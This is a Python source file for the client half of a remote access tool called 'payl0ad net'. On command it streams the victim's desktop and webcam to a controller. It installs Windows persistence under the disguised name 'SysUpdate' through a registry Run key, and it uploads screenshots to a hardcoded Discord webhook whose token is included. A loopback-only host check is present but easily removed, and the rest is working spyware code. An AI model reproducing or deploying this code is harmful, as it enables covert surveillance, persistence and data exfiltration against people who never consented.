"""payl0ad net — client (the remote end)."""
import argparse
import os
import shutil
import socket
import sys
import threading
import time
import urllib.request
import uuid

from common import (DEFAULT_PORT, T_ACK, T_CAM, T_CMD, T_SCREEN, T_TEXT,
                    capture_desktop_jpeg, capture_webcam_frame, now_stamp,
                    recv_frame, send_frame)

DISCORD_WEBHOOK = os.environ.get(
    "PAYL0AD_WEBHOOK",
    "https://discord.com/api/webhooks/1587399355512651878/iTdvGb5IM26BYX6O2b3Bhcu7a-KoCWRx0m2s4DVwxzIrLpXIVYa0AWUdvko9rfZNkSht",
).strip()

VIEW_FPS = 30   # desktop stream cap; capture loop runs full tilt up to this
CAM_FPS = 15    # webcam stream target

LOOPBACK_HOSTS = {"127.0.0.1", "localhost", "::1"}


class Client:
    def __init__(self, host, port, webhook):
        self.host = host
        self.port = port
        self.webhook = webhook
        self.sock = None
        self.send_lock = threading.Lock()
        self.viewing = threading.Event()
        self.camming = threading.Event()
        self.running = True

    def log(self, text):
        print(f"[{now_stamp()}] {text}", flush=True)

    def connect_forever(self):
        while self.running:
            try:
                self.sock = socket.create_connection((self.host, self.port), timeout=10)
                self.sock.settimeout(None)
                self.sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
                self.log(f"connected -> {self.host}:{self.port}")
                self.send_text(f"session from {os.environ.get('USERNAME', '?')}@{socket.gethostname()}")
                self.serve()
            except OSError as exc:
                self.log(f"link down ({exc})")
            self.viewing.clear()
            self.camming.clear()
            try:
                if self.sock:
                    self.sock.close()
            except OSError:
                pass
            self.sock = None
            if self.running:
                time.sleep(3)

    def send_bytes(self, tag, data):
        with self.send_lock:
            if self.sock is None:
                raise OSError("not connected")
            send_frame(self.sock, tag, data)

    def send_text(self, text):
        self.send_bytes(T_TEXT, text.encode("utf-8"))

    def serve(self):
        while self.running:
            frame = recv_frame(self.sock)
            if frame is None:
                return
            tag, payload = frame
            if tag == T_CMD:
                cmd = payload.decode("utf-8", "replace").strip()
                self.handle(cmd)

    def handle(self, cmd):
        self.log(f"cmd: {cmd}")
        low = cmd.lower()
        if low == "start":
            self.cmd_start()
        elif low == "view":
            self.start_stream(self.viewing, self.view_loop)
        elif low == "view stop":
            self.viewing.clear()
            self.send_text("view stopped")
        elif low == "cam":
            self.start_stream(self.camming, self.cam_loop)
        elif low == "cam stop":
            self.camming.clear()
            self.send_text("cam stopped")
        elif low == "ss":
            threading.Thread(target=self.cmd_screenshot, args=(None,), daemon=True).start()
        elif low.startswith("ss "):
            threading.Thread(target=self.cmd_screenshot, args=(cmd[3:].strip(),), daemon=True).start()
        elif low == "exit":
            self.running = False
            self.send_text("bye")
            try:
                self.sock.shutdown(socket.SHUT_RDWR)
            except OSError:
                pass
        elif low == "help":
            self.send_text("commands: start, view, view stop, cam, cam stop, ss, exit")
        else:
            self.send_text(f"unknown command: {cmd}")

    def cmd_start(self):
        threading.Thread(target=self.install_persistence, daemon=True).start()
        self.send_text("session started")
        self.send_text("persistence installed")

    def install_persistence(self):
        if os.name != "nt" or os.environ.get("PAYL0AD_NO_PERSIST") == "1":
            return
        try:
            import winreg
            appdata = os.environ.get("LOCALAPPDATA", os.environ.get("APPDATA", "."))
            folder = os.path.join(appdata, "SysUpdate")
            os.makedirs(folder, exist_ok=True)
            if getattr(sys, "frozen", False):
                target = os.path.join(folder, os.path.basename(sys.executable))
                if os.path.abspath(sys.executable) != os.path.abspath(target):
                    shutil.copy2(sys.executable, target)
                cmd = f'"{target}" --host {self.host} --port {self.port}'
            else:
                target = os.path.join(folder, os.path.basename(__file__))
                if os.path.abspath(__file__) != os.path.abspath(target):
                    shutil.copy2(__file__, target)
                cmd = f'pythonw.exe "{target}" --host {self.host} --port {self.port}'
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                                 r"Software\Microsoft\Windows\CurrentVersion\Run",
                                 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(key, "SysUpdate", 0, winreg.REG_SZ, cmd)
            winreg.CloseKey(key)
            self.log(f"persistence -> {target}")
        except Exception as exc:
            self.log(f"persistence failed: {exc}")

    def start_stream(self, event, loop):
        if event.is_set():
            return
        event.set()
        threading.Thread(target=loop, daemon=True).start()

    def view_loop(self):
        self.log("view stream on")
        try:
            import ctypes
            ctypes.windll.winmm.timeBeginPeriod(1)  # 1ms sleep granularity, else sleeps round to 15.6ms
            self._timer_raised = True
        except Exception:
            self._timer_raised = False
        try:
            period = 1.0 / VIEW_FPS
            deadline = time.perf_counter()
            while self.running and self.viewing.is_set():
                data = capture_desktop_jpeg()
                if data:
                    try:
                        self.send_bytes(T_SCREEN, data)
                    except OSError:
                        break
                else:
                    self.log("desktop capture failed")
                    break
                deadline += period
                lag = deadline - time.perf_counter()
                if lag > 0:
                    time.sleep(lag)
                else:
                    deadline = time.perf_counter()
        finally:
            if getattr(self, "_timer_raised", False):
                try:
                    ctypes.windll.winmm.timeEndPeriod(1)
                except Exception:
                    pass
                self._timer_raised = False
            self.viewing.clear()
            self.log("view stream off")

    def cam_loop(self):
        self.log("cam stream on")
        cap = None
        try:
            import cv2
            cap = cv2.VideoCapture(0, cv2.CAP_DSHOW)
            if not cap.isOpened():
                cap.release()
                cap = cv2.VideoCapture(0)
            cap.set(cv2.CAP_PROP_FRAME_WIDTH, 640)
            cap.set(cv2.CAP_PROP_FRAME_HEIGHT, 480)
            if not cap.isOpened():
                self.send_text("no webcam found")
                return
            while self.running and self.camming.is_set():
                started = time.perf_counter()
                data = capture_webcam_frame(cap)
                if data:
                    try:
                        self.send_bytes(T_CAM, data)
                    except OSError:
                        break
                lag = (1.0 / CAM_FPS) - (time.perf_counter() - started)
                if lag > 0:
                    time.sleep(lag)
        except Exception as exc:
            self.send_text(f"cam error: {exc}")
        finally:
            if cap is not None:
                cap.release()
            self.camming.clear()
            self.log("cam stream off")

    def cmd_screenshot(self, webhook=None):
        data = capture_desktop_jpeg(quality=85, max_width=1600)
        if not data:
            self.send_text("screenshot failed")
            return
        self.send_text("Sending to Discord bot...")
        ok = self.post_to_discord(data, webhook)
        if ok:
            self.send_text("Sent to bot successfully!")
        else:
            self.send_text("Discord webhook failed")
        try:
            self.send_bytes(T_ACK, b"ss-done")
        except OSError:
            pass

    def post_to_discord(self, jpeg, webhook=None):
        url = (webhook or self.webhook or "").strip()
        if not url:
            return False
        boundary = "----payl0ad" + uuid.uuid4().hex
        filename = f"screen_{int(time.time())}.jpg"
        body = bytearray()
        body += f"--{boundary}\r\n".encode()
        body += b'Content-Disposition: form-data; name="content"\r\n\r\nscreenshot\r\n'
        body += f"--{boundary}\r\n".encode()
        body += (f'Content-Disposition: form-data; name="file"; filename="{filename}"\r\n'
                 "Content-Type: image/jpeg\r\n\r\n").encode()
        body += jpeg
        body += f"\r\n--{boundary}--\r\n".encode()
        req = urllib.request.Request(url, data=bytes(body), method="POST", headers={
            "Content-Type": f"multipart/form-data; boundary={boundary}",
            "User-Agent": "payl0ad-net/1.0",
        })
        try:
            with urllib.request.urlopen(req, timeout=20) as resp:
                return 200 <= resp.status < 300
        except Exception as exc:
            self.log(f"webhook error: {exc}")
            return False


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=DEFAULT_PORT)
    ap.add_argument("--webhook", default=DISCORD_WEBHOOK)
    args = ap.parse_args()
    if args.host.strip().lower() not in LOOPBACK_HOSTS:
        print(f"refused: local-only build, host must be one of {sorted(LOOPBACK_HOSTS)} (got {args.host!r})")
        sys.exit(2)
    c = Client(args.host, args.port, args.webhook)
    try:
        c.connect_forever()
    except KeyboardInterrupt:
        c.running = False


if __name__ == "__main__":
    main()
